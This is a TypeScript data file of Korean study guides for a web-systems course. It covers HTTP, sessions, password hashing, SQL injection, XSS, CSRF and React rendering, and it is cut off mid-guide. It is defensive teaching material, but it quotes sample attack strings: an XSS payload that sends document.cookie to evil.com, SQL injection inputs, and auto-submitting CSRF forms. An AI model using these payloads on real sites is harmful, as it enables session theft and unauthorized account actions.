import { TopicStudyGuide } from '../../types';

export const EECS485_GUIDES: Record<string, TopicStudyGuide> = {
  // ===================== EECS 485 · Web Systems =====================
  'um-485-1': {
    summary:
      'HTTP는 웹의 모든 통신을 지탱하는 무상태(Stateless) 애플리케이션 계층 프로토콜이며, 그 위에 쿠키·세션 인증과 TLS(HTTPS)를 얹어야 안전한 웹 서비스가 성립합니다. UMich EECS 485에서는 P2(Flask SSR 기반 Insta485)와 P3(React REST API)를 직접 구현하면서 REST 엔드포인트 설계, Salt+해시 비밀번호 검증, 그리고 실무와 시험 단골인 웹 보안 3대 취약점(SQL Injection, XSS, CSRF)의 공격·방어 원리를 코드 수준에서 완벽히 다룹니다. 이 주제는 백엔드 면접과 EECS 485 중간고사에서 가장 출제 비중이 높은 핵심 기반입니다.',
    sections: [
      {
        heading: '1. HTTP 요청/응답 구조, 메서드 특성 및 RESTful API 설계',
        body: [
          'HTTP(HyperText Transfer Protocol)는 클라이언트가 요청(Request)을 보내고 서버가 응답(Response)을 반환하는 텍스트 기반 클라이언트-서버 프로토콜입니다. 모든 HTTP 메시지는 시작 줄(Start Line: 메서드·경로·버전 또는 상태코드), 키-값 형태의 헤더(Headers: Host, Content-Type, Cookie, Authorization 등), 빈 줄(CRLF), 그리고 선택적 본문(Body)으로 구성됩니다. 핵심 속성은 무상태(Stateless)라는 점으로, 서버는 프로토콜 차원에서 이전 요청의 맥락을 자동으로 기억하지 않으므로 모든 요청이 스스로를 설명하거나 인증 토큰을 동반해야 합니다.',
          'REST(Representational State Transfer) 아키텍처는 URL로 리소스(명사)를 식별하고 HTTP 메서드로 행위(동사)를 표현합니다. EECS 485 P2/P3의 Insta485에서는 HTML 폼이 GET/POST만 지원하므로 P2에서는 POST /likes/?target=/ 와 같은 PRG(Post-Redirect-Get) 패턴을 쓰고, P3의 JSON REST API에서는 GET /api/v1/posts/, POST /api/v1/likes/?postid=3, DELETE /api/v1/likes/1/ 처럼 메서드와 상태코드(200, 201, 204, 400, 403, 404)를 엄격히 구분합니다.',
          '시험에서 반드시 구분해야 하는 메서드 성질은 안전성(Safe: 서버 상태를 바꾸지 않음)과 멱등성(Idempotent: 같은 요청을 1번 보내나 N번 보내나 최종 서버 상태가 동일함)입니다. GET은 안전하고 멱등하며, PUT과 DELETE는 상태를 바꾸므로 안전하지 않지만 여러 번 호출해도 결과가 같아 멱등합니다. 반면 POST는 호출할 때마다 새 리소스(예: 새 댓글, 새 게시글)를 생성할 수 있으므로 안전하지도 멱등하지도 않습니다.',
        ],
        bullets: [
          'GET: 조회 전용(Safe=O, Idempotent=O), 본문 대신 쿼리스트링(?size=10&page=0) 사용, 브라우저 캐싱 가능',
          'POST: 리소스 생성 또는 비멱등 작업(Safe=X, Idempotent=X), 요청 Body에 폼/JSON 전달, 성공 시 201 Created 또는 302 Found(PRG)',
          'PUT / DELETE: 전체 교체 및 삭제(Safe=X, Idempotent=O), 삭제 성공 후 반환 바디가 없으면 204 No Content',
          '주요 상태코드: 2xx 성공(200/201/204), 3xx 리다이렉트(301/302), 4xx 클라이언트 오류(400 Bad Request, 401 Unauthorized, 403 Forbidden, 404 Not Found, 409 Conflict), 5xx 서버 오류(500)',
          'PRG(Post-Redirect-Get) 패턴: POST 처리 후 200 HTML 대신 302 Redirect를 반환해 사용자가 새로고침할 때 중복 결제/중복 댓글이 발생하는 사고를 방지',
        ],
      },
      {
        heading: '2. HTTPS(TLS), 쿠키·세션 인증과 안전한 비밀번호 저장',
        body: [
          '평문 HTTP는 공용 Wi-Fi 같은 중간 경로에서 누구나 패킷을 도청(Eavesdropping)하거나 변조(Tampering)할 수 있습니다. HTTPS는 HTTP와 TCP 사이에 TLS(Transport Layer Security) 계층을 삽입하여 세 가지를 보장합니다: CA(Certificate Authority)가 서명한 X.509 인증서를 통한 서버 신원 인증, 비대칭키(ECDHE/RSA)로 안전하게 세션 대칭키를 교환하는 핸드셰이크, 그리고 실제 트래픽을 고속 대칭키(AES-GCM)로 암호화하는 기밀성·무결성 보호입니다.',
          '무상태 HTTP에서 로그인 상태를 유지하는 정석은 쿠키 기반 서버 세션(Server-Side Session)입니다. 사용자가 올바른 아이디/비밀번호로 로그인하면 서버는 추측 불가능한 세션 ID(또는 Flask처럼 서버 비밀키로 서명된 세션 쿠키)를 Set-Cookie 헤더로 발급합니다. 이후 브라우저는 동일 오리진(Origin: 스킴+호스트+포트) 요청마다 Cookie 헤더를 자동으로 첨부합니다. 이때 세션 쿠키에는 자바스크립트 접근을 차단하는 HttpOnly, HTTPS에서만 전송하는 Secure, 타 사이트 요청 시 쿠키 전송을 제한하는 SameSite=Lax/Strict 속성을 반드시 설정해야 합니다.',
          '비밀번호는 절대 평문으로 저장하거나 복호화 가능한 암호화(Encryption)를 써서는 안 되며, 반드시 단방향 해시(One-way Hash)를 적용해야 합니다. 또한 단순 SHA-256만 쓰면 같은 비밀번호를 쓰는 사용자들의 해시값이 같아져 사전 계산된 레인보우 테이블(Rainbow Table) 공격에 즉시 뚫립니다. 따라서 사용자마다 암호학적으로 안전한 난수 Salt를 생성해 결합한 뒤, EECS 485 P2 방식(sha512$salt$hash)이나 실무 표준인 의도적으로 느린 키 유도 함수(Argon2id, bcrypt, PBKDF2)로 저장해야 무차별 대입(Brute-force) 공격까지 지연시킬 수 있습니다.',
        ],
        bullets: [
          'TLS 핸드셰이크: 비대칭키(공개키/개인키)는 연산이 무거우므로 인증서 검증과 대칭 세션키 합의에만 쓰고, 본문 암호화는 빠른 대칭키(AES) 사용',
          '쿠키 보안 3대 플래그: HttpOnly(document.cookie 차단 → XSS 탈취 방어), Secure(HTTPS 전용 전송), SameSite=Lax/Strict(크로스 사이트 요청 쿠키 차단 → CSRF 완화)',
          '비밀번호 저장 공식: stored = f"{algo}${salt}${hash(salt + password)}" — 검증 시 저장된 salt를 꺼내 동일 연산 후 hmac.compare_digest()로 상수 시간 비교(타이밍 공격 방지)',
          '인증(Authentication, 401) vs 인가(Authorization, 403): 누구인지 확인되지 않으면 401, 로그인은 했지만 타인의 게시글을 삭제하려 하면 403',
        ],
      },
      {
        heading: '3. SQL Injection과 XSS: 데이터와 코드의 경계 붕괴',
        body: [
          '웹 보안 취약점의 상당수는 "신뢰할 수 없는 사용자 입력(데이터)"이 인터프리터에 의해 "실행 가능한 명령어(코드)"로 오해석될 때 발생합니다. SQL Injection(SQLi)은 백엔드에서 사용자 입력을 SQL 문자열에 그대로 이어 붙일 때(f-string, + 연산) 발생합니다. 공격자가 입력에 따옴표와 SQL 키워드를 넣으면 원래 쿼리의 구문 트리(AST) 자체가 변조되어 인증을 우회하거나 전체 테이블을 덤프·삭제할 수 있습니다. 근본적인 방어는 Parameterized Query(Prepared Statement)를 사용하여 SQL 템플릿을 먼저 컴파일하고 사용자 입력은 순수 리터럴 값으로만 바인딩하는 것입니다.',
          'XSS(Cross-Site Scripting)는 같은 원리가 서버 DB가 아닌 "피해자의 브라우저 HTML/JS 엔진"에서 발생하는 공격입니다. 공격자가 게시글이나 댓글에 <script>fetch("https://evil.com/?c="+document.cookie)</script> 같은 악성 스크립트를 심어두고(Stored XSS), 다른 사용자가 해당 페이지를 열면 브라우저는 이를 정상 서버가 내려준 스크립트로 믿고 피해자의 오리진 권한(SOP) 안에서 실행합니다. 검색어 쿼리가 그대로 화면에 반사되는 Reflected XSS와 클라이언트 JS가 innerHTML을 오염시키는 DOM-based XSS도 같은 계열입니다.',
          'XSS의 1차 방어는 출력 시점의 컨텍스트별 이스케이핑(HTML Escaping: < → &lt;, > → &gt;, " → &quot;)입니다. Jinja2 템플릿({{ comment }})과 React JSX({comment})는 기본적으로 자동 이스케이핑을 수행하지만, Jinja2의 |safe 필터나 React의 dangerouslySetInnerHTML, 또는 검증 없는 href="javascript:..." 속성을 쓰면 방어막이 뚫립니다. 여기에 CSP(Content-Security-Policy) 헤더로 인라인 스크립트 실행을 금지하고 쿠키에 HttpOnly를 걸면 심층 방어(Defense in Depth)가 완성됩니다.',
        ],
        bullets: [
          'SQLi 방어 핵심: 입력값 블랙리스트 필터링(예: OR 단어 제거)은 우회 가능하므로 불완전하며, 반드시 DB 드라이버의 Placeholder(?, %s)로 코드와 데이터를 분리',
          'Stored XSS(DB에 영구 저장, 모든 조회자 감염) vs Reflected XSS(악성 URL 클릭 시 1회성 반사) vs DOM XSS(클라이언트 JS가 DOM 직접 조작)',
          'XSS 방어 3겹: ① 자동 HTML 이스케이핑(Jinja2/React 기본값 유지) ② HttpOnly 쿠키로 세션 탈취 차단 ③ Content-Security-Policy(CSP) 헤더로 신뢰 출처 스크립트만 허용',
          '주의: HTTPS는 전송 구간 암호화일 뿐이므로 SQLi, XSS, CSRF 같은 애플리케이션 계층 공격을 전혀 막아주지 못함',
        ],
      },
      {
        heading: '4. CSRF(Cross-Site Request Forgery)와 동일 출처 정책(SOP)',
        body: [
          'CSRF는 공격자가 피해자 브라우저에서 스크립트를 실행하지 않고도(즉, XSS 없이도) 피해자의 권한으로 정상 서버에 상태 변경 요청을 보내는 공격입니다. 원인은 브라우저의 기본 동작에 있습니다: 피해자가 insta485.com에 로그인해 세션 쿠키를 보유한 상태에서 악성 사이트 evil.com을 방문하면, evil.com에 숨겨진 <form method="POST" action="https://insta485.com/accounts/delete/">가 자동으로 submit될 때 브라우저가 insta485.com의 쿠키를 자동으로 함께 실어 보냅니다. 서버 입장에서는 유효한 세션 쿠키가 왔으므로 정당한 사용자의 요청으로 착각합니다.',
          '브라우저의 동일 출처 정책(SOP, Same-Origin Policy)은 evil.com의 자바스크립트가 insta485.com의 응답 본문을 "읽는" 것은 차단하지만, 크로스 사이트로 요청을 "보내는" 것 자체(HTML form submit, img 태그)는 막지 않습니다. 바로 이 "읽기는 차단되지만 쓰기 요청은 도달한다"는 비대칭성이 CSRF가 성립하는 이유입니다.',
          'CSRF 방어의 정석은 Synchronizer Token Pattern(CSRF 토큰)입니다. 서버가 세션마다 암호학적으로 예측 불가능한 난수 토큰을 생성해 HTML 폼의 hidden input이나 커스텀 헤더(X-CSRF-Token)에 넣어 두고, 상태 변경 요청(POST/PUT/DELETE)이 오면 요청의 토큰과 세션의 토큰이 일치하는지 검증합니다. SOP 덕분에 evil.com은 피해자의 HTML 페이지를 읽어 CSRF 토큰 값을 훔칠 수 없으므로 위조 요청이 차단됩니다. 여기에 쿠키의 SameSite=Lax 또는 Strict 속성을 병행하면 크로스 사이트 POST 요청에 쿠키 자체가 실리지 않아 이중으로 안전해집니다.',
        ],
        bullets: [
          'CSRF 성립 3조건: ① 쿠키 기반 자동 인증 사용 ② 공격자가 요청 파라미터를 모두 예측 가능 ③ 상태 변경 작업(송금, 삭제, 비밀번호 변경)에 추가 검증 없음',
          'CSRF 토큰이 작동하는 이유: SOP가 evil.com에서 정상 사이트의 DOM/응답 읽기를 막아 공격자가 사용자의 비밀 토큰을 알아낼 수 없음',
          'GET 요청으로 상태를 변경하면 안 되는 이유: <img src="https://bank.com/transfer?to=evil&amt=100"> 한 줄로 쿠키가 실려 CSRF가 성립하며 SameSite=Lax로도 톱레벨 GET 이동은 막히지 않음',
          'CORS(Cross-Origin Resource Sharing): SOP를 완화해 허용된 출처의 JS가 응답을 읽을 수 있게 하는 메커니즘 — Access-Control-Allow-Origin: * 와 Access-Control-Allow-Credentials: true 는 함께 쓸 수 없음',
        ],
      },
    ],
    comparisonTable: {
      title: '웹 보안 3대 공격 비교: SQL Injection vs XSS vs CSRF',
      headers: ['구분', 'SQL Injection (SQLi)', 'XSS (Cross-Site Scripting)', 'CSRF (Cross-Site Request Forgery)'],
      rows: [
        [
          '공격 실행 위치',
          '백엔드 데이터베이스 엔진',
          '피해자의 웹 브라우저 (JS 엔진)',
          '피해자 브라우저가 전송 → 백엔드 서버에서 실행',
        ],
        [
          '악용하는 신뢰 관계',
          'DB가 백엔드 쿼리 문자열을 신뢰',
          '피해자 브라우저가 정상 웹사이트의 HTML/JS를 신뢰',
          '정상 백엔드 서버가 피해자 브라우저의 자동 쿠키를 신뢰',
        ],
        [
          '대표 공격 페이로드',
          "' OR '1'='1' --",
          '<script>fetch("https://evil.com/steal?c="+document.cookie)</script>',
          '<form action="https://victim.com/delete" method="POST"> 자동 제출',
        ],
        [
          '피해 결과',
          '인증 우회, 전체 DB 유출·변조·삭제',
          '세션 탈취(비 HttpOnly), DOM 변조, 피해자 권한으로 임의 API 호출(CSRF 토큰까지 탈취 가능)',
          '피해자 몰래 계정 삭제, 송금, 이메일/비밀번호 변경 등 상태 변경',
        ],
        [
          '핵심 방어 기법',
          'Parameterized Query (Prepared Statement: ?, %s)',
          '컨텍스트별 HTML 이스케이핑 + CSP 헤더 + HttpOnly 쿠키',
          '예측 불가 CSRF 토큰 검증 + SameSite=Lax/Strict 쿠키',
        ],
      ],
    },
    workedExamples: [
      {
        title: '예제 1: SQL Injection 인증 우회 트레이스와 Parameterized Query 방어',
        problem:
          '취약한 Flask 로그인 핸들러가 cur.execute(f"SELECT username FROM users WHERE username = \'{u}\' AND password = \'{p}\'") 를 실행한다. 공격자가 u에 admin\' -- 를 입력하고 p에 아무 값이나 넣었을 때 DB가 실행하는 최종 SQL과 인증이 뚫리는 이유, 그리고 Parameterized Query 및 Salt 해시로 고쳤을 때의 실행 차이를 단계별로 추적하라.',
        steps: [
          '1단계 (취약한 문자열 결합): 파이썬 f-string이 사용자 입력을 그대로 삽입하면 DB에 전달되는 SQL은 SELECT username FROM users WHERE username = \'admin\' -- \' AND password = \'anything\' 이 된다.',
          '2단계 (구문 변조 발생): SQL에서 -- 는 이후 줄 끝까지 주석(Comment)으로 처리한다. 따라서 AND password = \'anything\' 조건 전체가 삭제되고, DB는 사실상 SELECT username FROM users WHERE username = \'admin\' 만 실행해 비밀번호 검증 없이 admin 행을 반환한다.',
          '3단계 (Parameterized Query 적용): cur.execute("SELECT username, password FROM users WHERE username = ?", (u,)) 로 변경하면 SQLite 드라이버가 SQL 구조(WHERE username = <PARAM>)를 먼저 파싱·컴파일한다.',
          '4단계 (안전한 바인딩 실행): 이제 u 값인 "admin\' --" 는 SQL 문법이 아니라 문자 그대로 따옴표와 하이픈이 들어간 10글자 문자열 리터럴로 비교된다. 그런 이름의 사용자는 DB에 없으므로 빈 결과가 반환되어 공격이 완전히 무력화된다.',
          '5단계 (EECS 485 P2 비밀번호 해시 검증): 정상 사용자가 u="awdeorio"로 조회되어 DB에서 "sha512$a458fe...$8c19e2..." 를 꺼냈다면, "$"로 분리해 salt를 추출하고 hashlib.sha512((salt + p).encode()).hexdigest() 를 계산한 뒤 hmac.compare_digest()로 저장된 해시와 비교한다.',
        ],
        answer:
          '문자열 보간은 입력의 따옴표와 주석(--)이 SQL AST를 변조해 비밀번호 조건을 무력화하지만, Parameterized Query는 SQL 파싱과 데이터 바인딩을 분리해 입력을 순수 리터럴로만 취급하므로 SQLi를 근본 차단한다.',
      },
      {
        title: '예제 2: POST /accounts/delete/ 엔드포인트의 CSRF 공격 시나리오와 토큰 방어 트레이스',
        problem:
          'Insta485 사용자가 로그인한 상태(쿠키: session=abc123, SameSite 미설정)에서 공격자의 블로그 evil.com을 열었다. evil.com에는 숨겨진 iframe과 자동 제출 폼이 심어져 있다. CSRF 방어가 없을 때 계정이 삭제되는 과정과, CSRF 토큰을 도입했을 때 공격이 실패하는 과정을 단계별로 추적하라.',
        steps: [
          '1단계 (사전 상태): 피해자 브라우저는 insta485.com에 로그인되어 세션 쿠키 session=abc123을 저장하고 있다. 서버의 POST /accounts/delete/ 는 오직 session["username"] 존재 여부만 확인한다.',
          '2단계 (공격 페이지 로드): 피해자가 evil.com을 방문하면 페이지 내 JS가 <form method="POST" action="https://insta485.com/accounts/delete/"> 를 자동 submit() 한다.',
          '3단계 (브라우저의 쿠키 자동 첨부): 브라우저는 요청 목적지가 insta485.com임을 보고, 요청을 시작한 출처가 evil.com임에도 불구하고 저장해 둔 session=abc123 쿠키를 HTTP 요청 헤더에 자동으로 첨부한다. 서버는 유효한 세션을 확인하고 피해자의 계정을 삭제한다.',
          '4단계 (CSRF 토큰 방어 도입): 이제 서버는 로그인 시 난수 토큰 csrf_token = secrets.token_hex(32) 를 세션에 저장하고, 정상 삭제 페이지 HTML 폼에 <input type="hidden" name="csrf_token" value="9f4a..."> 를 렌더링한다.',
          '5단계 (공격 차단 원리): evil.com이 다시 위조 POST를 보내려 해도 9f4a... 값을 알 수 없다. evil.com의 JS가 fetch("https://insta485.com/accounts/delete/")로 폼 HTML을 몰래 읽어오려 해도 브라우저의 SOP(Same-Origin Policy)가 크로스 오리진 응답 읽기를 차단한다. 결국 토큰이 누락·불일치하여 서버가 403 Forbidden으로 요청을 거부한다.',
        ],
        answer:
          'CSRF 토큰은 요청 바디/헤더에 세션 전용 비밀 난수를 요구함으로써, 쿠키는 자동 첨부할 수 있지만 SOP 때문에 정상 페이지의 토큰은 읽을 수 없는 공격자의 한계를 정확히 이용해 위조 요청을 403으로 차단한다.',
      },
    ],
    codeExample: {
      title: 'EECS 485 P2 스타일: 안전한 SQLite 로그인, Salt 해시 검증 및 CSRF 방어 (Python/Flask)',
      language: 'python',
      code: `import hashlib
import hmac
import secrets
import uuid
import flask

def hash_password(raw_password: str) -> str:
    """EECS 485 P2 형식(algorithm$salt$hash)으로 비밀번호 해시 생성."""
    algorithm = "sha512"
    salt = uuid.uuid4().hex
    salted = (salt + raw_password).encode("utf-8")
    digest = hashlib.new(algorithm, salted).hexdigest()
    return f"{algorithm}\${salt}\${digest}"

def verify_password(stored_hash: str, raw_password: str) -> bool:
    """저장된 salt로 재해싱 후 상수 시간 비교로 타이밍 공격 방지."""
    algorithm, salt, expected_digest = stored_hash.split("$")
    salted = (salt + raw_password).encode("utf-8")
    actual_digest = hashlib.new(algorithm, salted).hexdigest()
    return hmac.compare_digest(actual_digest, expected_digest)

@app.route("/accounts/login/", methods=["POST"])
def login():
    username = flask.request.form.get("username", "")
    password = flask.request.form.get("password", "")
    # Parameterized Query로 SQL Injection 원천 차단
    cur = get_db().execute(
        "SELECT username, password FROM users WHERE username = ?",
        (username,),
    )
    user = cur.fetchone()
    if user is None or not verify_password(user["password"], password):
        flask.abort(403)
    # 로그인 성공 시 세션 고정 방지 + 예측 불가 CSRF 토큰 발급
    flask.session.clear()
    flask.session["logname"] = user["username"]
    flask.session["csrf_token"] = secrets.token_hex(32)
    return flask.redirect(flask.url_for("show_index"))

@app.route("/accounts/delete/", methods=["POST"])
def delete_account():
    if "logname" not in flask.session:
        flask.abort(403)
    form_token = flask.request.form.get("csrf_token", "")
    if not hmac.compare_digest(form_token, flask.session.get("csrf_token", "")):
        flask.abort(403)
    get_db().execute("DELETE FROM users WHERE username = ?", (flask.session["logname"],))
    flask.session.clear()
    return flask.redirect(flask.url_for("show_login"))`,
      walkthrough: [
        'hash_password()는 사용자마다 128비트 랜덤 uuid4().hex salt를 붙여 동일한 비밀번호를 쓰는 사용자끼리도 완전히 다른 해시를 갖게 해 레인보우 테이블을 무력화합니다.',
        'verify_password()는 == 대신 hmac.compare_digest()를 사용해 앞자리부터 일치 여부를 세는 타이밍 사이드채널 공격을 차단합니다.',
        'get_db().execute("... WHERE username = ?", (username,))는 튜플 바인딩을 사용해 SQL 구문과 사용자 입력을 분리합니다. 튜플 끝에 쉼표 (username,)가 빠지면 파이썬에서 문자열로 인식되어 에러가 납니다.',
        '로그인 성공 시 flask.session.clear()로 기존 세션을 초기화하고 secrets.token_hex(32)로 256비트 CSRF 토큰을 새로 발급합니다.',
        'delete_account()는 세션 인증과 CSRF 토큰을 모두 검증한 뒤 PRG 패턴(flask.redirect)으로 리다이렉트합니다.',
      ],
    },
    pitfalls: [
      'HTTPS(TLS)를 적용하면 SQL Injection, XSS, CSRF가 모두 해결된다고 착각하는 실수: HTTPS는 네트워크 중간자 도청·변조만 막을 뿐, 서버에 도달한 악성 입력 자체는 정상 암호화 채널을 타고 그대로 실행됩니다.',
      'XSS와 CSRF의 방어 수단을 반대로 암기하는 실수: HttpOnly 쿠키는 XSS에 의한 document.cookie 탈취를 막지만, CSRF는 브라우저가 쿠키를 자동 첨부하므로 HttpOnly로 절대 막을 수 없습니다. 반대로 XSS가 뚫리면 공격 스크립트가 페이지 내 CSRF 토큰까지 읽어올 수 있으므로 CSRF 방어도 함께 무너집니다.',
      'EECS 485 P2에서 SQLite Parameterized Query 작성 시 단일 파라미터에 쉼표를 빼먹어 (username)으로 쓰는 실수: 파이썬에서는 반드시 1-튜플 (username,)로 전달해야 합니다.',
      '비밀번호 검증 시 암호화(AES)를 쓰거나, 전역 고정 Pepper/Salt 하나를 모든 유저에게 공유하는 실수: Salt는 반드시 유저마다 고유한 랜덤 값이어야 하며 해시와 함께 DB에 저장합니다.',
    ],
    practiceTask:
      'EECS 485 P2 Insta485의 댓글 작성 엔드포인트 POST /comments/?target=/ 를 설계하세요. (1) 비로그인 요청 처리, (2) SQL Injection 방어 쿼리, (3) Stored XSS가 렌더링 시점에 어떻게 방어되는지, (4) CSRF 방어 절차를 모두 포함한 의사코드 또는 Flask 코드를 작성해 보세요.',
    practiceHint:
      '세션 확인(403), CSRF 토큰 비교(hmac.compare_digest), SQLite INSERT문의 (?, ?, ?) 바인딩, Jinja2 템플릿의 {{ comment.text }} 자동 이스케이핑, 그리고 마지막 302 Redirect(PRG)를 순서대로 점검하세요.',
    practiceSolution:
      '1) flask.session에 "logname"이 없으면 abort(403). 2) form["csrf_token"]과 session["csrf_token"]을 hmac.compare_digest로 검증해 불일치 시 abort(403). 3) cur.execute("INSERT INTO comments(owner, postid, text) VALUES (?, ?, ?)", (logname, postid, text))로 Parameterized Query 실행하여 SQLi 차단. 4) PRG 패턴으로 target URL(오픈 리다이렉트 방지를 위해 내부 상대 경로 검증 후)로 redirect(target) 반환. 5) index.html 렌더링 시 Jinja2의 {{ comment.text }}가 <script>를 &lt;script&gt;로 자동 이스케이핑하므로 Stored XSS가 실행되지 않음.',
    quizzes: [
      {
        question: '다음 HTTP 메서드 중 안전(Safe)하지 않지만 멱등(Idempotent)한 메서드의 조합으로 옳은 것은?',
        options: [
          'GET, HEAD',
          'POST, PUT',
          'PUT, DELETE',
          'POST, DELETE',
        ],
        answerIndex: 2,
        explanation:
          'PUT(전체 교체)과 DELETE(삭제)는 서버 상태를 변경하므로 안전(Safe)하지 않지만, 동일한 요청을 여러 번 반복해도 서버의 최종 상태가 1번 실행했을 때와 동일하므로 멱등(Idempotent)합니다. GET은 안전하고 멱등하며, POST는 둘 다 아닙니다.',
      },
      {
        question: '세션 쿠키에 HttpOnly 플래그를 설정했을 때 직접적으로 방어할 수 있는 공격과 방어할 수 없는 공격의 짝은?',
        options: [
          '방어 가능: SQL Injection / 방어 불가: XSS',
          '방어 가능: XSS를 통한 document.cookie 탈취 / 방어 불가: CSRF',
          '방어 가능: CSRF / 방어 불가: XSS를 통한 document.cookie 탈취',
          '방어 가능: 네트워크 스니핑 / 방어 불가: SQL Injection',
        ],
        answerIndex: 1,
        explanation:
          'HttpOnly는 클라이언트 JavaScript에서 document.cookie로 쿠키를 읽는 것을 막아 XSS에 의한 세션 탈취를 완화합니다. 그러나 CSRF는 JS가 쿠키를 읽는 것이 아니라 브라우저가 HTTP 요청에 쿠키를 자동 첨부하는 메커니즘을 악용하므로 HttpOnly로 막을 수 없습니다.',
      },
      {
        question: '비밀번호를 DB에 저장할 때 사용자마다 고유한 랜덤 Salt를 추가해 해싱하는 가장 핵심적인 이유는?',
        options: [
          '관리자가 필요할 때 원래 비밀번호를 복호화해 안내하기 위해',
          '해시 계산 속도를 최대한 빠르게 만들기 위해',
          '사전 계산된 레인보우 테이블 공격과 동일 비밀번호 사용자 간의 해시 중복 노출을 막기 위해',
          'SQL Injection 공격 시 쿼리 파싱을 차단하기 위해',
        ],
        answerIndex: 2,
        explanation:
          '랜덤 Salt를 사용자마다 다르게 부여하면 같은 비밀번호("password123")를 쓰는 두 사용자도 전혀 다른 해시값을 가지게 되며, 미리 계산해 둔 레인보우 테이블을 사용할 수 없게 됩니다.',
      },
      {
        question: 'Synchronizer Token Pattern(CSRF 토큰)이 evil.com의 위조 POST 요청을 막을 수 있는 근본적인 브라우저 보안 원리는 무엇인가?',
        options: [
          '브라우저는 크로스 사이트 HTML <form> 제출 자체를 전면 금지하기 때문',
          'Same-Origin Policy(SOP) 때문에 evil.com의 스크립트가 정상 사이트의 HTML 응답을 읽어 CSRF 토큰을 알아낼 수 없기 때문',
          'CSRF 토큰이 요청 본문 전체를 TLS로 암호화해 주기 때문',
          'CSRF 토큰을 사용하면 서버가 세션 쿠키를 더 이상 발급하지 않기 때문',
        ],
        answerIndex: 1,
        explanation:
          '브라우저는 크로스 사이트 폼 전송(쓰기 요청)은 허용하지만, SOP가 다른 출처의 응답 본문 읽기를 차단하므로 공격자는 피해자 세션에 발급된 예측 불가 CSRF 토큰을 훔칠 수 없습니다.',
      },
    ],
    resources: [
      {
        label: 'UMich EECS 485 공식 코스 웹사이트',
        url: 'https://eecs485.org/',
        type: 'doc',
      },
      {
        label: 'MDN Web Docs — HTTP 개요 (한국어)',
        url: 'https://developer.mozilla.org/ko/docs/Web/HTTP/Overview',
        type: 'doc',
      },
      {
        label: 'MDN Web Docs — 웹 보안 가이드 (한국어)',
        url: 'https://developer.mozilla.org/ko/docs/Web/Security',
        type: 'doc',
      },
    ],
  },

  'um-485-2': {
    summary:
      '현대 웹 프론트엔드와 백엔드의 경계는 "HTML을 언제, 어디서 생성하는가"에 따라 정적 사이트 생성(SSG), 서버 사이드 렌더링(SSR), 클라이언트 사이드 렌더링(CSR/React SPA)으로 나뉩니다. UMich EECS 485의 전반부 3개 프로젝트는 정확히 이 진화 과정을 몸소 체험하도록 설계되어 있습니다: P1(Jinja2 정적 사이트 생성기) → P2(Flask+SQLite 서버 사이드 Insta485) → P3(REST API + React 클라이언트 사이드 Insta485). 각 아키텍처의 트레이드오프와 React의 상태(State), useEffect 비동기 생명주기, Race Condition 방어를 정확히 이해해야 P3 디버깅과 시험 서술형을 정복할 수 있습니다.',
    sections: [
      {
        heading: '1. 웹 아키텍처의 3단계 진화: SSG(P1) → SSR(P2) → CSR/SPA(P3)',
        body: [
          '정적 사이트 생성(SSG, Static Site Generation)은 요청이 오기 전 빌드 타임(Build Time)에 템플릿과 데이터를 결합해 완성된 HTML 파일들을 미리 디스크에 생성해 두는 방식입니다. EECS 485 P1에서는 파이썬 스크립트가 JSON 데이터와 Jinja2 템플릿을 읽어 html/index.html 등을 생성합니다. 서버는 요청 시 디스크의 파일만 그대로 내어주면 되므로 응답 속도가 가장 빠르고 CDN 캐싱이 극대화되지만, 로그인한 사용자마다 다른 화면을 보여주거나 실시간 댓글·좋아요를 반영하는 동적 인터랙션에는 한계가 있습니다.',
          '서버 사이드 렌더링(SSR, Server-Side Rendering)은 요청 타임(Request Time)에 웹 서버가 DB를 조회하고 템플릿 엔진으로 매번 새로운 HTML을 조립해 응답합니다. EECS 485 P2에서 Flask가 SQLite에서 팔로우한 사용자의 게시글을 SELECT한 뒤 Jinja2로 완성된 HTML을 내려주는 구조가 전형적인 SSR입니다. 초기 화면 표시(FCP)가 빠르고 검색엔진 크롤러(SEO)가 완성된 HTML을 즉시 읽을 수 있지만, 좋아요 버튼 하나만 눌러도 서버로 POST → 302 Redirect → 전체 HTML 재다운로드 및 화면 깜빡임이 발생해 UX가 투박하고 서버 CPU 부하가 큽니다.',
          '클라이언트 사이드 렌더링(CSR, React SPA)은 초기 요청 시 서버가 거의 비어 있는 HTML 껍데기(<div id="reactEntry">)와 JavaScript 번들(bundle.js)만 전송합니다. 이후 브라우저에서 React가 실행되며 fetch()로 백엔드 REST API(/api/v1/posts/)에 순수 JSON 데이터만 비동기 요청하고, DOM을 부분 업데이트합니다. EECS 485 P3처럼 좋아요 클릭, 댓글 추가, 무한 스크롤이 페이지 새로고침 없이 즉각 반영되어 앱 같은 UX를 제공하지만, 초기 JS 번들 다운로드·파싱 시간(TTI)이 길어질 수 있고 별도 SSR/프리렌더링 없이는 SEO에 불리합니다.',
        ],
        bullets: [
          'P1 (SSG): HTML 생성 시점 = 빌드 타임 / 장점: 최고 속도·보안·CDN 캐싱 / 한계: 사용자별 개인화·실시간 DB 쓰기 불가',
          'P2 (SSR): HTML 생성 시점 = 매 HTTP 요청마다 서버 / 장점: 우수한 SEO·단순한 상태 관리 / 한계: 매 상호작용마다 전체 페이지 리로드 발생',
          'P3 (CSR / SPA): HTML 생성 시점 = 브라우저 런타임(JS) / 장점: 부분 갱신·부드러운 UX·백엔드 API 재사용(웹/모바일) / 한계: 초기 번들 로딩 지연·클라이언트 상태 복잡도 증가',
          '현대 하이브리드 트렌드(Next.js 등): 초기 진입은 SSR/SSG로 빠르게 내려주고(Hydration), 이후 페이지 전환은 CSR처럼 동작해 양쪽 장점을 결합',
        ],
      },
      {
        heading: '2. React 핵심 모델: 선언적 UI, Virtual DOM, Props vs State',
        body: [
          '전통적인 명령형 DOM 조작(jQuery, document.getElementById)은 "좋아요 버튼이 눌리면 카운트 텍스트를 1 늘리고 버튼 클래스를 active로 바꾸고..."처럼 상태 변화에 따른 모든 DOM 수정 절차를 개발자가 일일이 관리해야 해 버그가 폭증합니다. React는 이를 UI = f(state)라는 선언적(Declarative) 모델로 바꿉니다. 개발자는 "현재 state가 이러할 때 화면이 어떤 모습이어야 하는지"만 JSX로 선언하면, state가 바뀔 때마다 React가 이전 Virtual DOM 트리와 새 Virtual DOM 트리를 비교(Reconciliation/Diffing)해 실제로 바뀐 최소한의 실제 DOM 노드만 자동 패치합니다.',
